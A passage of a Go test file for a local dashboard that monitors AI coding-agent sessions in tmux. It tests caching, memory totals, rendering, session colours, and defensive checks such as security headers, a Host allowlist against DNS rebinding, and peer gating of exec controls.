	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "alive", TmuxSession: "work", TmuxPane: "%1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "dead", TmuxSession: "work", TmuxPane: "%80", EventType: "Stop", PayloadJSON: "{}"})
	// buildDashboardData reads its own clock, so stamp the seeded listing an hour
	// ahead: paneTTL can never lapse mid-test and real tmux is never run.
	peek := &peekConfig{cache: &paneCache{set: map[string]livePane{"%1": {session: "work"}}, at: now.Add(time.Hour)}}
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	r.RemoteAddr = "127.0.0.1:5555"
	r.Host = "127.0.0.1:4555"
	data, err := buildDashboardData(r, db, newCICache(nil), peek, &actionConfig{})
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, a := range data.Agents {
		got = append(got, a.SessionID)
	}
	if !slices.Equal(got, []string{"alive"}) {
		t.Fatalf("roster = %q, want only the live-pane session", got)
	}
}

// A live-pane row takes its tree's memory from paneCache.mem, with peek off,
// and the heading totals cover it; a paneless row counts with no memory. A
// queued row with a live pane counts too; a ledger row whose pane is gone does not.
func TestBuildDashboardDataAgentMemory(t *testing.T) {
	db := openTestDB(t)
	now := time.Now()
	ts := now.UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "alive", TmuxSession: "work", TmuxPane: "%1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "paneless", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "q", Cwd: "/q", TmuxSession: "work", TmuxPane: "%3", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "gone", Cwd: "/g", TmuxSession: "work", TmuxPane: "%4", EventType: "Stop", PayloadJSON: "{}"})
	// Every memo stamped an hour ahead, so neither tmux, /proc nor gh is ever run.
	cache := &paneCache{set: map[string]livePane{"%1": {session: "work", pid: 4242}, "%3": {session: "work", pid: 4243}}, at: now.Add(time.Hour)}
	cache.memo = paneMem{kb: map[string]int64{"%1": 2048, "%3": 1024, "%4": 9999}, at: now.Add(time.Hour)}
	ci := newCICache(nil)
	ci.m["/q"] = cwdEntry[ciResult]{val: ciResult{Queue: "queued", QueuePos: 1}, at: now.Add(time.Hour)}
	l, _ := testLedger(nil)
	l.record([]Agent{queuedRow("gone")}, now) // %4 is not live, so dropDeadPanes drops its row and only the ledger keeps it
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	data, err := buildDashboardData(r, db, ci, &peekConfig{cache: cache}, &actionConfig{ledger: l})
	if err != nil {
		t.Fatal(err)
	}
	if len(data.QueuedAgents) != 1 || data.QueuedAgents[0].SessionID != "q" || !slices.Equal(ledgerIDs(data.LedgerRows), []string{"gone"}) {
		t.Fatalf("queued %+v, ledger %v; want [q] and [gone]", data.QueuedAgents, ledgerIDs(data.LedgerRows))
	}
	mem := map[string]int64{}
	for _, a := range data.Agents {
		mem[a.SessionID] = a.MemKB
	}
	if mem["alive"] != 2048 || mem["paneless"] != 0 {
		t.Errorf("MemKB by session = %v, want alive=2048 paneless=0", mem)
	}
	if data.AgentCount != 3 || data.AgentMemKB != 3072 {
		t.Errorf("totals = %d, %d, want 3, 3072", data.AgentCount, data.AgentMemKB)
	}
	const memSpan = `<span class="ck-cardmeta" title="memory of`
	render := func(d dashboardData) string {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}
	body := render(data)
	_, after, _ := strings.Cut(body, memSpan)
	if span, _, _ := strings.Cut(after, "</span>"); !strings.Contains(body, agentHeading(3)) || !strings.HasSuffix(span, `">3 MB`) {
		t.Errorf("card head lacks the count or the memory total:\n%s", body)
	}
	data.Debug = true
	body = render(data)
	for id, want := range map[string]string{"alive": "2 MB", "paneless": "—"} {
		if !strings.Contains(rowHTML(t, body, id), `<td class="mem" data-label="mem">`+want+`</td>`) {
			t.Errorf("debug mem cell of %s lacks %q:\n%s", id, want, body)
		}
	}
	data.AgentMemKB = 0
	if body := render(data); strings.Contains(body, memSpan) {
		t.Errorf("unknown memory still renders a total:\n%s", body)
	}
}

// agentTotals counts every roster row, but a queue or ledger row only while its
// session has a live pane, and sums memory once per pane.
func TestAgentTotals(t *testing.T) {
	d := dashboardData{
		Agents:       []Agent{{SessionID: "r1"}, {SessionID: "r2"}, {SessionID: "r3"}},
		QueuedAgents: []Agent{{SessionID: "q-live"}, {SessionID: "q-gone"}},
		LedgerRows:   []ledgerRow{{Agent: Agent{SessionID: "l-live"}}, {Agent: Agent{SessionID: "l-gone"}}},
	}
	// r2 and r3 share a pane (a superseded session, say); r1 has no live pane.
	live := map[string]string{"r2": "%2", "r3": "%2", "q-live": "%5", "l-live": "%6"}
	mem := map[string]int64{"%2": 100, "%5": 20, "%6": 3, "%9": 9999}
	if n, kb := agentTotals(d, live, mem); n != 5 || kb != 123 {
		t.Fatalf("agentTotals = %d, %d, want 5, 123", n, kb)
	}
}

// cwdCache.get: nil-safe, skips an empty cwd, memoises a miss for cwdTTL (an
// entry is fresh while now-at < cwdTTL), and refreshes once that has elapsed.
func TestCwdCacheGet(t *testing.T) {
	now := time.Date(2026, 10, 13, 12, 0, 0, 0, time.UTC)
	var nilCache *cwdCache[string]
	if got := nilCache.get("/wt", now); got != "" {
		t.Errorf("nil cache: got %q, want empty", got)
	}
	if got := (&cwdCache[string]{m: map[string]cwdEntry[string]{}}).get("/wt", now); got != "" {
		t.Errorf("nil lookup: got %q, want empty", got)
	}

	calls := 0
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		calls++
		return "val:" + cwd
	}}
	if got := c.get("", now); got != "" || calls != 0 {
		t.Errorf("empty cwd: got %q after %d lookups, want empty after 0", got, calls)
	}
	if got := c.get("/wt", now); got != "val:/wt" || calls != 1 {
		t.Fatalf("miss: got %q after %d lookups, want val:/wt after 1", got, calls)
	}
	if got := c.get("/wt", now.Add(cwdTTL-time.Second)); got != "val:/wt" || calls != 1 {
		t.Errorf("within TTL: got %q after %d lookups, want cached after 1", got, calls)
	}
	if got := c.get("/wt", now.Add(cwdTTL)); got != "val:/wt" || calls != 2 {
		t.Errorf("at TTL: got %q after %d lookups, want refreshed after 2", got, calls)
	}
}

// A cache with its own ttl keeps an entry that long instead of cwdTTL.
func TestCwdCacheOwnTTL(t *testing.T) {
	now := time.Date(2026, 10, 13, 12, 0, 0, 0, time.UTC)
	calls := 0
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, ttl: 5 * time.Minute, lookup: func(string) string {
		calls++
		return "v"
	}}
	c.get("o/r", now)
	if c.get("o/r", now.Add(4*time.Minute)); calls != 1 {
		t.Errorf("at 4m: %d lookups, want 1 (still fresh)", calls)
	}
	if c.get("o/r", now.Add(5*time.Minute)); calls != 2 {
		t.Errorf("at 5m: %d lookups, want 2 (stale)", calls)
	}
}

// expire makes a fresh entry stale so the next get re-runs lookup, but a second
// expire inside ciForceMinInterval is a no-op, bounding how often clients can force gh.
func TestCwdCacheExpire(t *testing.T) {
	now := time.Date(2026, 10, 13, 12, 0, 0, 0, time.UTC)
	calls := 0
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		calls++
		return "val:" + cwd
	}}
	c.get("/wt", now)
	if !c.expire(now.Add(time.Second)) {
		t.Fatal("first expire: want it to take effect")
	}
	if c.get("/wt", now.Add(time.Second)); calls != 2 {
		t.Fatalf("after expire: %d lookups, want 2", calls)
	}
	if c.expire(now.Add(time.Second + ciForceMinInterval - time.Nanosecond)) {
		t.Error("second expire inside the interval: want a no-op")
	}
	if c.get("/wt", now.Add(2*time.Second)); calls != 2 {
		t.Errorf("after throttled expire: %d lookups, want still 2", calls)
	}
	if !c.expire(now.Add(time.Second + ciForceMinInterval)) {
		t.Error("expire once the interval has passed: want it to take effect")
	}
}

// Concurrent gets for one cwd share a single in-flight lookup.
func TestCwdCacheGetSingleFlight(t *testing.T) {
	now := time.Date(2026, 10, 13, 12, 0, 0, 0, time.UTC)
	var calls atomic.Int32
	started, release := make(chan struct{}), make(chan struct{})
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		if calls.Add(1) == 1 {
			close(started)
		}
		<-release
		return "val:" + cwd
	}}
	const n = 8
	got := make(chan string, n)
	go func() { got <- c.get("/wt", now) }()
	<-started
	for range n - 1 {
		go func() { got <- c.get("/wt", now) }()
	}
	// Give the waiters time to reach the in-flight lookup; without single-flight
	// each would start its own, and a late one just hits the cached entry.
	time.Sleep(50 * time.Millisecond)
	close(release)
	for range n {
		if v := <-got; v != "val:/wt" {
			t.Errorf("got %q, want val:/wt", v)
		}
	}
	if calls.Load() != 1 {
		t.Errorf("%d lookups, want 1", calls.Load())
	}
}

// /api/state?force=1 bypasses a fresh CI entry; a plain poll serves it cached.
// A panicking lookup must not wedge its cwd: the next get runs a fresh lookup.
func TestCwdCacheGetSurvivesPanickingLookup(t *testing.T) {
	var calls atomic.Int32
	c := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(string) string {
		if calls.Add(1) == 1 {
			panic("boom")
		}
		return "ok"
	}}
	func() {
		defer func() { _ = recover() }()
		c.get("/wt", time.Now())
	}()
	got := make(chan string, 1)
	go func() { got <- c.get("/wt", time.Now()) }()
	select {
	case v := <-got:
		if v != "ok" {
			t.Errorf("get after panic = %q, want ok", v)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("get after a panicking lookup hung")
	}
}

func TestHandleStateForceRefreshesCI(t *testing.T) {
	db := openTestDB(t)
	cwd := "/home/me/wt/fix-168"
	insertEvent(db, Event{TS: time.Now().UTC().Format(time.RFC3339), SourceApp: "x", SessionID: "s1", Cwd: cwd, EventType: "Stop", PayloadJSON: "{}"})
	var calls atomic.Int32
	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{cwd: {val: ciResult{State: "pending"}, at: time.Now()}}, lookup: func(string) ciResult {
		calls.Add(1)
		return ciResult{State: "green"}
	}}
	for _, tc := range []struct {
		target string
		want   int32
	}{{"/api/state", 0}, {"/api/state?force=1", 1}, {"/api/state?force=1", 1}} { // the repeat is throttled
		rec := httptest.NewRecorder()
		handleState(rec, httptest.NewRequest(http.MethodGet, tc.target, nil), db, ci, &peekConfig{cache: newPaneCache()}, &actionConfig{})
		if rec.Code != http.StatusOK {
			t.Fatalf("%s: status=%d", tc.target, rec.Code)
		}
		if got := calls.Load(); got != tc.want {
			t.Errorf("%s: %d CI lookups, want %d", tc.target, got, tc.want)
		}
	}
}

// setWorktrees names the worktree dir only when it differs from a known branch,
// and never spends a lookup on a row that cannot show one.
func TestSetWorktrees(t *testing.T) {
	var mu sync.Mutex
	looked := map[string]bool{}
	roots := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		mu.Lock()
		looked[cwd] = true
		mu.Unlock()
		return filepath.Dir(cwd)
	}}
	agents := []Agent{
		{Branch: "fix-12", Cwd: "/wt/fix-12/x"},
		{Branch: "fix-1288", Cwd: "/wt/gh-1308/x"},
		{BranchGuess: "x", Cwd: "/wt/guess/x"},
		{Branch: "feature/foo", Cwd: "/wt/foo/x"},
		{Branch: "main", Cwd: "/wt/clodhopper/x"},
		{Branch: "master", Cwd: "/wt/legacy/x"},
	}
	setWorktrees(agents, roots, time.Now())
	for i, want := range []string{"", "gh-1308", "", "", "", ""} {
		if agents[i].Worktree != want {
			t.Errorf("agents[%d].Worktree = %q, want %q", i, agents[i].Worktree, want)
		}
	}
	for _, cwd := range []string{"/wt/guess/x", "/wt/clodhopper/x", "/wt/legacy/x"} {
		if looked[cwd] {
			t.Errorf("looked up %s, whose row has no branch or is on main/master", cwd)
		}
	}
	if len(agents) != 6 || agents[2].Cwd != "/wt/guess/x" || agents[4].Cwd != "/wt/clodhopper/x" || agents[5].Cwd != "/wt/legacy/x" {
		t.Errorf("setWorktrees reordered or dropped the caller's rows: %+v", agents)
	}
}

// An activity row takes the Worktree of the roster rows on its (app, branch), or
// none when they disagree (two clones of app y both on dev).
func TestBuildDashboardDataActivityWorktree(t *testing.T) {
	db := openTestDB(t)
	ts := time.Now().UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "s", Branch: "fix-1288", Cwd: "/wt/gh-1308/internal", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "y", SessionID: "t", Branch: "dev", Cwd: "/a/one/internal", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "y", SessionID: "u", Branch: "dev", Cwd: "/b/two/internal", EventType: "Stop", PayloadJSON: "{}"})
	peek := &peekConfig{roots: &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: filepath.Dir}}
	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{}}
	data, err := buildDashboardData(httptest.NewRequest(http.MethodGet, "/", nil), db, ci, peek, &actionConfig{})
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]string{}
	for _, c := range data.Activity {
		got[c.SourceApp] = c.Worktree
	}
	if len(data.Activity) != 2 {
		t.Fatalf("Activity = %+v, want one row each for x and y", data.Activity)
	}
	if got["x"] != "gh-1308" {
		t.Errorf("agreeing-dir case: x Worktree = %q, want gh-1308", got["x"])
	}
	if got["y"] != "" {
		t.Errorf("disagreeing-clones case: y Worktree = %q, want none", got["y"])
	}
}

// The branch cells show "branch / dir" while the actions' data-branch stays bare.
func TestContentTemplate_WorktreeSuffix(t *testing.T) {
	d := dashboardData{
		Debug:       true, // the activity table renders only under debug
		ExecEnabled: true,
		Agents:      []Agent{{SessionID: "s1", Branch: "fix-1288", Worktree: "gh-1308", Cwd: "/wt/gh-1308", HasPane: true}},
		Activity:    []SourceCount{{SourceApp: "x", Branch: "fix-1288", Worktree: "gh-1308", Count: 1}},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()
	if !strings.Contains(html, `>fix-1288<span class="worktree"> / gh-1308</span><`) {
		t.Errorf("roster branch cell must show fix-1288 / gh-1308 with a muted suffix:\n%s", html)
	}
	if !strings.Contains(html, `<td class="branch" data-label="branch"><span>fix-1288<span class="worktree"><span aria-hidden="true"> / </span><span class="ck-sr">, worktree directory </span>gh-1308</span></span></td>`) {
		t.Errorf("activity branch cell must show fix-1288 / gh-1308 (suffix muted) in ONE wrapping span (a phone-width flex td) and announce the dir:\n%s", html)
	}
	if !strings.Contains(html, `aria-label="fix-1288, worktree directory gh-1308`) {
		t.Errorf("aria-label must read the dir as a separate phrase:\n%s", html)
	}
	if !strings.Contains(html, `data-branch="fix-1288"`) {
		t.Errorf("data-branch must stay the bare branch:\n%s", html)
	}
}

// Repo (which the PR link needs) is resolved only for a row with a live pane: a
// pane-less row at the same cwd never has a capture to link.
func TestBuildDashboardDataRepoOnlyForLivePane(t *testing.T) {
	db := openTestDB(t)
	now := time.Now()
	ts := now.UTC().Format(time.RFC3339)
	cwd := "/home/me/wt/fix-141"
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "live", Cwd: cwd, TmuxSession: "work", TmuxPane: "%1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "paneless", Cwd: cwd, EventType: "Stop", PayloadJSON: "{}"})
	// Both caches are stamped an hour ahead so neither tmux nor git ever runs.
	peek := &peekConfig{
		enabled: true,
		cache:   &paneCache{set: map[string]livePane{"%1": {session: "work"}}, at: now.Add(time.Hour)},
		repos: &cwdCache[string]{m: map[string]cwdEntry[string]{cwd: {val: "o/r", at: now.Add(time.Hour)}}, lookup: func(string) string {
			t.Error("unexpected lookup")
			return ""
		}},
	}
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	r.RemoteAddr = "127.0.0.1:5555"
	r.Host = "127.0.0.1:4555"
	data, err := buildDashboardData(r, db, newCICache(nil), peek, &actionConfig{})
	if err != nil {
		t.Fatal(err)
	}
	repos := map[string]string{}
	for _, a := range data.Agents {
		repos[a.SessionID] = a.Repo
	}
	if len(repos) != 2 || repos["live"] != "o/r" || repos["paneless"] != "" {
		t.Fatalf("Repo by session = %q, want live=o/r and paneless empty", repos)
	}
}

// Both peer-gated view flags collapse for a peer that fails remoteAllowed: the
// LAN caller gets a read-only board with no action buttons, no CSRF token to
// drive even the exec-free "end" by hand, and no ⤢ peek control — /api/pane
// execs tmux and would 403 that peer anyway, so offering the button would only
// be a dead control.
func TestBuildDashboardDataPeerGatesExecAndPeek(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	ci := newCICache(nil)
	peek := &peekConfig{enabled: true}
	cfg := &actionConfig{enabled: true, token: "tok"}

	loop := httptest.NewRequest(http.MethodGet, "/", nil)
	loop.RemoteAddr = "127.0.0.1:5555"
	loop.Host = "127.0.0.1:4555"
	got, err := buildDashboardData(loop, db, ci, peek, cfg)
	if err != nil {
		t.Fatal(err)
	}
	if !got.ExecEnabled || !got.PeekEnabled {
		t.Fatalf("loopback peer: ExecEnabled=%v PeekEnabled=%v, want both true", got.ExecEnabled, got.PeekEnabled)
	}

	lan := httptest.NewRequest(http.MethodGet, "/", nil)
	lan.RemoteAddr = "192.168.1.5:5555"
	lan.Host = "127.0.0.1:4555"
	got, err = buildDashboardData(lan, db, ci, peek, cfg)
	if err != nil {
		t.Fatal(err)
	}
	if got.ExecEnabled {
		t.Error("LAN peer: ExecEnabled = true, want false")
	}
	if got.PeekEnabled {
		t.Error("LAN peer: PeekEnabled = true, want false (/api/pane execs tmux and is peer-gated)")
	}
}

// serveMuxFor builds the real routed handler (as runServe does), bound to
// 100.64.0.2 with one extra allowed name.
func serveMuxFor(t *testing.T) http.Handler {
	t.Helper()
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	t.Cleanup(func() { db.Close() })
	t.Setenv("CLODHOPPER_ALLOWED_HOSTS", "board.tailnet.ts.net")
	t.Setenv("HOME", t.TempDir()) // else a render reads the developer's real ~/.claude/sessions
	peek, act := newServeConfigs("100.64.0.2", false, paneLinesDefault, false)
	return newServeMux(db, newCICache(nil), peek, act, nil)
}

func serveGet(h http.Handler, target, host string) *httptest.ResponseRecorder {
	r := httptest.NewRequest(http.MethodGet, target, nil)
	r.Host = host
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, r)
	return rec
}

// Through the mux, not the handlers: the catch-all 404 and the 421 are written
// by no handler at all, so only middleware around the mux can harden them.
func TestServeMux_SetsSecurityHeaders(t *testing.T) {
	h := serveMuxFor(t)
	want := map[string]string{
		"X-Frame-Options":         "DENY",
		"X-Content-Type-Options":  "nosniff",
		"Referrer-Policy":         "no-referrer",
		"Content-Security-Policy": "frame-ancestors 'none'; base-uri 'none'; object-src 'none'",
	}
	for _, c := range []struct {
		target, host string
		code         int
	}{
		{"/", "127.0.0.1:4555", http.StatusOK},
		{"/api/state", "127.0.0.1:4555", http.StatusOK},
		{"/nope", "127.0.0.1:4555", http.StatusNotFound},
		{"/", "attacker.example:4555", http.StatusMisdirectedRequest},
	} {
		rec := serveGet(h, c.target, c.host)
		if rec.Code != c.code {
			t.Fatalf("%s (Host %s): status=%d, want %d", c.target, c.host, rec.Code, c.code)
		}
		for k, v := range want {
			if got := rec.Header().Get(k); got != v {
				t.Errorf("%s (Host %s): %s = %q, want %q", c.target, c.host, k, got, v)
			}
		}
	}
}

// DNS rebinding: a page whose name resolves to the dashboard is same-origin, so
// the read-only routes must refuse any Host that does not name this dashboard.
func TestServeMux_HostAllowlist(t *testing.T) {
	h := serveMuxFor(t)
	for _, target := range []string{"/", "/api/state"} {
		rec := serveGet(h, target, "attacker.example:4555")
		if rec.Code != http.StatusMisdirectedRequest {
			t.Errorf("%s: rebound Host status=%d, want 421", target, rec.Code)
		}
		for _, host := range []string{"127.0.0.1:4555", "localhost:4555", "[::1]:4555", "100.64.0.2:4555", "board.tailnet.ts.net:4555"} {
			if rec := serveGet(h, target, host); rec.Code != http.StatusOK {
				t.Errorf("%s (Host %s): status=%d, want 200", target, host, rec.Code)
			}
		}
	}
}

func TestViewSignature_IgnoresIdleButTracksEvents(t *testing.T) {
	base := dashboardData{
		Events:   []Event{{ID: 2}, {ID: 1}},
		Agents:   []Agent{{SessionID: "s1", Status: statusWorking, IdleSecs: 10, IdleSince: 100}},
		Activity: []SourceCount{{SourceApp: "myapp", Count: 2}},
	}

	// Only idle advanced (more seconds, earlier IdleSince) — signature must hold.
	idled := base
	idled.Agents = []Agent{{SessionID: "s1", Status: statusWorking, IdleSecs: 999, IdleSince: 1}}
	if viewSignature(base) != viewSignature(idled) {
		t.Error("signature changed on idle-only difference")
	}

	// A genuinely new event must move the signature.
	newEvent := base
	newEvent.Events = []Event{{ID: 3}, {ID: 2}, {ID: 1}}
	if viewSignature(base) == viewSignature(newEvent) {
		t.Error("signature unchanged after a new event")
	}

	// A status flip (e.g. agent went to "waiting for you") must move it too.
	flipped := base
	flipped.Agents = []Agent{{SessionID: "s1", Status: statusWaiting, IdleSecs: 10, IdleSince: 100}}
	if viewSignature(base) == viewSignature(flipped) {
		t.Error("signature unchanged after a status change")
	}

	// A change in the running-subagent count repaints the badge text.
	oneSub, moreSubs := base, base
	oneSub.Agents = []Agent{{SessionID: "s1", Status: statusSubagents, IdleSecs: 10, IdleSince: 100, Subagents: 1}}
	moreSubs.Agents = []Agent{{SessionID: "s1", Status: statusSubagents, IdleSecs: 10, IdleSince: 100, Subagents: 2}}
	if viewSignature(oneSub) == viewSignature(moreSubs) {
		t.Error("signature unchanged after a subagent count change")
	}

	// One subagent stopping as another starts keeps the count but moves the anchor.
	moved := oneSub
	moved.Agents = []Agent{{SessionID: "s1", Status: statusSubagents, IdleSecs: 10, IdleSince: 100, Subagents: 1, SubagentSince: 200}}
	if viewSignature(oneSub) == viewSignature(moved) {
		t.Error("signature unchanged after the subagent start anchor moved")
	}

	// A shell joining the subagent changes the badge from "1 agent" to "2 tasks".
	plusShell := oneSub
	plusShell.Agents = []Agent{{SessionID: "s1", Status: statusSubagents, IdleSecs: 10, IdleSince: 100, Subagents: 1, Shells: 1}}
	if viewSignature(oneSub) == viewSignature(plusShell) {
		t.Error("signature unchanged after a shell count change")
	}

	// A resume under a different launcher flips the 🔒/🤖 marker in place.
	relaunched := base
	relaunched.Agents = []Agent{{SessionID: "s1", Status: statusWorking, IdleSecs: 10, IdleSince: 100, Launcher: "nono"}}
	if viewSignature(base) == viewSignature(relaunched) {
		t.Error("signature unchanged after a launcher change")
	}
}

func TestSessColor(t *testing.T) {
	// Deterministic: same id -> same color across calls.
	first := sessColor("abc123")
	second := sessColor("abc123")
	if first != second {
		t.Errorf("sessColor not deterministic: %q != %q", first, second)
	}
	// Empty id -> empty string (no chip/tint).
	if got := sessColor(""); got != "" {
		t.Errorf("sessColor(\"\") = %q, want \"\"", got)
	}
	// Any non-empty id maps into the palette.
	for _, id := range []string{"a", "session-1", "7f3c9a01", "xyz", "deadbeef"} {
		if c := sessColor(id); !slices.Contains(sessPalette, c) {
			t.Errorf("sessColor(%q) = %q, not in palette", id, c)
		}
	}
}

func TestAssignSessColors(t *testing.T) {
	mkAgents := func(ids ...string) []Agent {
		out := make([]Agent, len(ids))
		for i, id := range ids {
			out[i] = Agent{SessionID: id, firstSeq: i} // firstSeq = arrival order
		}
		return out
	}

	// Distinctness: a roster no larger than the palette gets unique colors,
	// regardless of hash collisions — the greedy probe deconflicts them.
	ids := []string{"alpha", "bravo", "charlie", "delta", "echo", "foxtrot", "golf"}
	got := assignSessColors(mkAgents(ids...), nil)
	owner := map[string]string{}
	for _, id := range ids {
		c := got[id]
		if c == "" {
			t.Fatalf("no color for %q", id)
		}
		if prev, ok := owner[c]; ok {
			t.Errorf("color %s shared by %q and %q; want distinct", c, prev, id)
		}
		owner[c] = id
	}

	// Incumbents keep their color when a newer agent arrives.
	before := assignSessColors(mkAgents("alpha", "bravo", "charlie"), nil)
	after := assignSessColors(mkAgents("alpha", "bravo", "charlie", "delta"), nil)
	for _, id := range []string{"alpha", "bravo", "charlie"} {
		if before[id] != after[id] {
			t.Errorf("incumbent %q recolored on add: %s -> %s", id, before[id], after[id])
		}
	}
	if after["delta"] == "" {
		t.Error("newcomer delta got no color")
	}

	// Empty session ids are skipped (no chip/tint to render).
	withEmpty := assignSessColors(mkAgents("alpha"), []Event{{SessionID: ""}})
	if _, ok := withEmpty[""]; ok {
		t.Error("empty session id should not be assigned a color")
	}

	// A session that appears only in the events log (not on the roster) still gets
	// a color, deconflicted against the roster agents.
	mixed := assignSessColors(mkAgents("alpha", "bravo"), []Event{{SessionID: "log-only"}, {SessionID: "alpha"}})
	if mixed["log-only"] == "" {
		t.Error("events-only session got no color")
	}
	if mixed["log-only"] == mixed["alpha"] || mixed["log-only"] == mixed["bravo"] {
		t.Errorf("events-only session %s collided with a roster agent", mixed["log-only"])
	}

	// More sessions than colors: everyone still gets a palette color (collisions
	// resume past the palette, but nothing panics or goes blank).
	many := make([]string, len(sessPalette)+3)
	for i := range many {
		many[i] = fmt.Sprintf("sess-%d", i)
	}
	all := assignSessColors(mkAgents(many...), nil)
	for _, id := range many {
		if !slices.Contains(sessPalette, all[id]) {
			t.Errorf("overflow session %q got %q, not in palette", id, all[id])
		}
	}
}

func TestSessPaletteIsHex(t *testing.T) {
	re := regexp.MustCompile(`^#[0-9a-fA-F]{6}$`)
	if len(sessPalette) == 0 {
		t.Fatal("sessPalette is empty")
	}
	for _, c := range sessPalette {
		// Guards against a future non-hex token being silently blanked to
		// "ZgotmplZ" by html/template's style-attribute escaper.
		if !re.MatchString(c) {
			t.Errorf("palette entry %q is not a #rrggbb hex literal", c)
		}
	}
}

func TestHandleDashboard_SessionColors(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	now := time.Now().UTC().Format(time.RFC3339)
	// One event with a session id, one without (some hooks carry no session_id).
	insertEvent(db, Event{TS: now, SourceApp: "myapp", Branch: "br", SessionID: "sess-abc",
		EventType: "PreToolUse", ToolName: "Bash", Summary: "Bash: ls", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: now, SourceApp: "myapp", EventType: "SessionStart",
		Summary: "SessionStart", PayloadJSON: "{}"})

	// The Recent-events row tint lives in a debug-gated section.
	body := getBody(t, db, "/?debug=1")
	// Only one session is visible, so assignSessColors hits no collision and hands
	// it its hash-preferred color — i.e. exactly sessColor("sess-abc").
	want := sessColor("sess-abc")

	// A colored chip is rendered for the session.
	if !strings.Contains(body, `class="chip"`) {
		t.Errorf("expected a session chip in output:\n%s", body)
	}
	// The session's color appears (chip + row tint both derive from it).
	if !strings.Contains(body, want) {
		t.Errorf("expected session color %q in output:\n%s", want, body)
	}
	// The row is tinted via color-mix against Canvas.
	if !strings.Contains(body, "color-mix") {
		t.Errorf("expected a color-mix row tint:\n%s", body)
	}
	// The activity table carries a column headed "session" (the tmux session
	// name); the roster's own session column was folded into the controls cell.
	if !strings.Contains(body, "<th>session</th>") {
		t.Errorf("expected a session column header:\n%s", body)
	}
	// Exactly one row carries an inline tint: the session-bearing Recent-events
	// row. The empty-session row's {{ if .SessionID }} guard skips the style attr
	// entirely, and the roster chip uses a solid background (not color-mix), so
	// neither matches. This proves the empty-session row is left untinted.
	if n := strings.Count(body, `style="background: color-mix`); n != 1 {
		t.Errorf("expected exactly 1 tinted row, got %d:\n%s", n, body)
	}
}

func TestViewSignature_TracksTmuxSession(t *testing.T) {
	base := dashboardData{
		Agents:   []Agent{{SessionID: "s1", TmuxSession: "alpha", Status: statusWorking}},
		Activity: []SourceCount{{SourceApp: "myapp", TmuxSession: "alpha", Count: 2}},
	}

	// Roster row differs only by tmux session name.
	rosterDiff := base
	rosterDiff.Agents = []Agent{{SessionID: "s1", TmuxSession: "beta", Status: statusWorking}}
	if viewSignature(base) == viewSignature(rosterDiff) {
		t.Error("signature unchanged after a roster tmux-session change")
	}

	// Activity row differs only by tmux session name.
	activityDiff := base
	activityDiff.Activity = []SourceCount{{SourceApp: "myapp", TmuxSession: "beta", Count: 2}}
	if viewSignature(base) == viewSignature(activityDiff) {
		t.Error("signature unchanged after an activity tmux-session change")
	}
}

func TestViewSignature_TracksCwd(t *testing.T) {
	// The roster renders each session's cwd (the branch cell's copy target), so a
	// session that moves worktrees must repaint — otherwise the board keeps
	// handing out a stale path.
	base := dashboardData{
		Agents: []Agent{{SessionID: "s1", Branch: "main", Cwd: "/w/one", Status: statusWorking}},
	}
	moved := base
	moved.Agents = []Agent{{SessionID: "s1", Branch: "main", Cwd: "/w/two", Status: statusWorking}}
	if viewSignature(base) == viewSignature(moved) {
		t.Error("signature unchanged after a roster cwd change")
	}
}

// The specific collision the %q in viewSignature prevents. These fields are free
// text and can contain the ":" that delimits them, so written unquoted one
// field's tail masquerades as the next field's head and two genuinely different
// rosters hash alike — a repaint that never happens, leaving a stale copy target
// on the board. Reverting %q to %s makes exactly this test fail, which the
// "some change is noticed" test above cannot do.
func TestViewSignature_DelimiterCannotBeSmuggled(t *testing.T) {
	// Branch "main:/w" + cwd "one" against branch "main" + cwd "/w:one". Both
	// concatenate to the same "…main:/w:one…" once the ":" separating branch from
	// cwd is indistinguishable from the ":" inside the data. Note the second
	// path's separator is the delimiter itself — a "/" there would NOT collide,
	// and the test would pass under %s too, i.e. prove nothing.
